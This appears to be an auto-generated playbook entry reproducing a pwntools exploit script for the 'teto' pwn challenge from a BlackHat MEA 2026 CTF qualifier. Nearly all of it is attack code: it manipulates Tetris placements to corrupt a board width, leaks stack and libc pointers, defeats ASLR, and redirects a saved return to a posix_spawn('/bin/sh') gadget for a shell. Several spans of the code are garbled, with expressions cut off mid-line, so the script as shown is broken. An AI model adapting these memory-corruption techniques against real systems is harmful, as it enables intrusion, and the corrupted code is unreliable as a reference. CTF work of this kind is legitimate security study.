# exploit agent

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-44289ABAF64DB659`
> Repository: stack1245/BlackHat-MEA-Qualification-CTF-2026
> Original path: pwn/Teto/output/support/exploit_agent.py
> Source: https://github.com/stack1245/BlackHat-MEA-Qualification-CTF-2026/blob/5107c93777bb3294eaabd5caa4ee6f2b2e569b08/pwn/Teto/output/support/exploit_agent.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** BlackHat MEA Qualification CTF 2026
**Difficulty:** 

## Description

Local exploit for teto, using the libc from the pinned Ubuntu 24.04 image.

## Concept

Local exploit for teto, using the libc from the pinned Ubuntu 24.04 image.

## Objective

Use the documented exploit agent script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- exploit agent
- binary_exploitation
- Python

## Tools

python, pwntools, gdb

## Phases

### analysis: Review the documented script

Local exploit for teto, using the libc from the pinned Ubuntu 24.04 image.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: exploit agent

Run the documented exploit agent script with challenge-specific values.

```python
#!/usr/bin/env python3
"""Local exploit for teto, using the libc from the pinned Ubuntu 24.04 image."""

import re
import time
from pathlib import Path

from pwn import args, context, log, process, remote, u64

from glibc_rand import glibc_sequence

CHALLENGE_ROOT = Path(__file__).resolve().parents[2]
BUNDLE = CHALLENGE_ROOT / "output" / "support"

context.binary = str(BUNDLE / "teto")
context.log_level = args.LOG_LEVEL or "info"

LIBDIR = BUNDLE
LOADER = LIBDIR / "ld-linux-x86-64.so.2"
MAIN_RETURN_OFFSET = 0x2A1CA

# GDB-validated Ubuntu 24.04 posix_spawn("/bin/sh", ...) entry.
SHELL_OFFSETS = (0x1111DA,)
BIT_PIECES = (86, 93, 94, 99, 101, 103, 106, 109)

PIECES = {
    0: ["####............", ".#...#...#...#..", "####............", ".#...#...#...#.."],
    1: ["##..##.........."] * 4,
    2: [".#..###.........", "#...##..#.......", "###..#..........", ".#..##...#......"],
    3: [".##.##..........", "#...##...#......", ".##.##..........", "#...##...#......"],
    4: ["##...##.........", ".#..##..#.......", "##...##.........", ".#..##..#......."],
    5: ["#...###.........", "##..#...#.......", "###...#.........", ".#...#..##......"],
    6: ["..#.###.........", "#...#...##......", "###.#...........", "##...#...#......"],
}

def piece_cells(kind, rotation):
    shape = PIECES[kind][rotation]
    return tuple((x, y) for y in range(4) for x in range(4) if shape[4 * y + x] == "#")

def clear_lines(board):
    lines = 0
    for y in range(20):
        if all((x, y) in board for x in range(10)):
            board = {
                (x, yy + 1 if yy = 10:
        return None
    if reserve_col9 and any(x + px == 9 for px, _ in cells):
        return None

    def collides(y):
        return any(
            y + py >= 20 or (y + py >= 0 and (x + px, y + py) in board)
            for px, py in cells
        )

    y = -2
    if collides(y):
        return None
    while not collides(y + 1):
        y += 1
    if y =60 cells.
    rotations = (0,) if kind == 0 and len(board) >= 60 else range(4)
    for rotation in rotations:
        for x in range(-3, 10):
            result = place(board, kind, rotation, x, allow_clear, reserve_col9)
            if result is None:
                continue
            updated, lines = result
            aggregate, maximum, holes, bumpiness, wells = features(updated)
            value = (
                0.76 * lines - 0.51 * aggregate - 0.76 * holes
                - 0.18 * bumpiness - 0.1 * wells - 0.5 * maximum
            )
            candidate = (value, -maximum, -holes, updated, rotation, x)
            if best is None or candidate[:3] > best[:3]:
                best = candidate
    if best is None:
        raise RuntimeError(f"bot has no placement for kind={kind}, occupied={len(board)}")
    return best[3], (best[4], best[5])

def make_plan():
    sequence = glibc_sequence(120)
    board = frozenset()
    plan = {}

    # Play normally through #70.  Then reserve column 9 so no vulnerable clear
    # occurs and build pressure to 66 cells for the trigger at #79.
    for index in range(79):
        build_pressure = index >= 71
        board, plan[index] = choose(
            board, sequence[index], allow_clear=not build_pressure,
            reserve_col9=build_pressure,
        )
    assert sequence[79] == sequence[80] == sequence[83] == 0
    assert len(board) >= 60

    # After width corruption, line clearing would use the bad stride.  Keep one
    # column empty and pre-plan every ordinary piece through the final bit write.
    for index in range(81, 110):
        if sequence[index] == 0:
            continue
        board, plan[index] = choose(
            board, sequence[index], allow_clear=False, reserve_col9=True,
        )
    return sequence, plan

def placement_command(kind, rotation, target_x):
    spawn_x = 3 if kind == 0 else 4
    delta = target_x - spawn_x
    return b"w" * rotation + (b"d" * delta if delta >= 0 else b"a" * -delta) + b" "

def drain(io, timeout=0.12):
    time.sleep(0.02)
    return io.recvrepeat(timeout)

def recv_complete_frame(io, width, timeout=5.0):
    """Receive until one complete rendered board of the requested width."""
    data = bytearray()
    row_pattern = re.compile(rb"\|[.#@]{" + str(width).encode() + rb"}\|\n")
    deadline = time.monotonic() + timeout
    while time.monotonic() = 20:
            return bytes(data)
    raise ValueError(f"timed out waiting for a complete width-{width} frame")

def start_target():
    if args.REMOTE:
        return remote(args.HOST or "127.0.0.1", int(args.PORT or 5000))
    return process([
        str(LOADER), "--library-path", str(LIBDIR), str(BUNDLE / "teto")
    ])

def decode_width90_pointer(render, pointer_offset):
    frames = re.findall(rb"\|([.#@]{80})\|", render)
    if len(frames) > 3)] |= 1  74), latching ceiling_pressure.
    io.send(b"ddw")
    leak74 = recv_complete_frame(io, 74)
    frame_pointer = decode_width74_stack_pointer(leak74)

    # #80: x=4 sets width bit 4 (74 -> 90).  At stride 12, row 8 is
    # stage+96 and therefore discloses main's saved libc return exactly.
    io.send(b"w")
    leak = recv_complete_frame(io, 80)
    main_return = decode_main_return(leak)
    pie_return = decode_width90_pointer(leak, 64)
    libc_base = main_return - MAIN_RETURN_OFFSET

    choices = []
    for shell_offset in SHELL_OFFSETS:
        target = libc_base + shell_offset
        if main_return | target != target:
            continue
        added = target & ~main_return
        # One I-lock is reserved for the file_actions constraint fix below.
        if added.bit_count()  {target:#x}")

    # Play #81 and #82, then #83 sets the high width byte at x=15.
    for index in (81, 82):
        io.send(placement_command(sequence[index], *plan[index]))
    io.send(b"d" * 11 + b"w")
    drain(io, 0.2)

    # At gadget rsp+0x48 (stage+176), the existing qword is _rtld_global.
    # Set bit 6 to turn it into _rtld_global+0x40.  Its `used` field is zero
    # and its actions pointer is NULL, satisfying cleanup as well.
    pending = [(176, 6)]
    added = target & ~main_return
    for absolute_bit in range(64):
        if added & (1 /dev/null")
        if args.TEST:
            print(io.recvrepeat(2).decode("latin-1", errors="replace"))
            io.close()
            return
        io.interactive()
        return
    log.failure("no compatible ASLR layout found within the attempt limit")

if __name__ == "__main__":
    main()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `stack1245/BlackHat-MEA-Qualification-CTF-2026`
- Path: `pwn/Teto/output/support/exploit_agent.py`
- Commit: `5107c93777bb3294eaabd5caa4ee6f2b2e569b08`
- URL: https://github.com/stack1245/BlackHat-MEA-Qualification-CTF-2026/blob/5107c93777bb3294eaabd5caa4ee6f2b2e569b08/pwn/Teto/output/support/exploit_agent.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
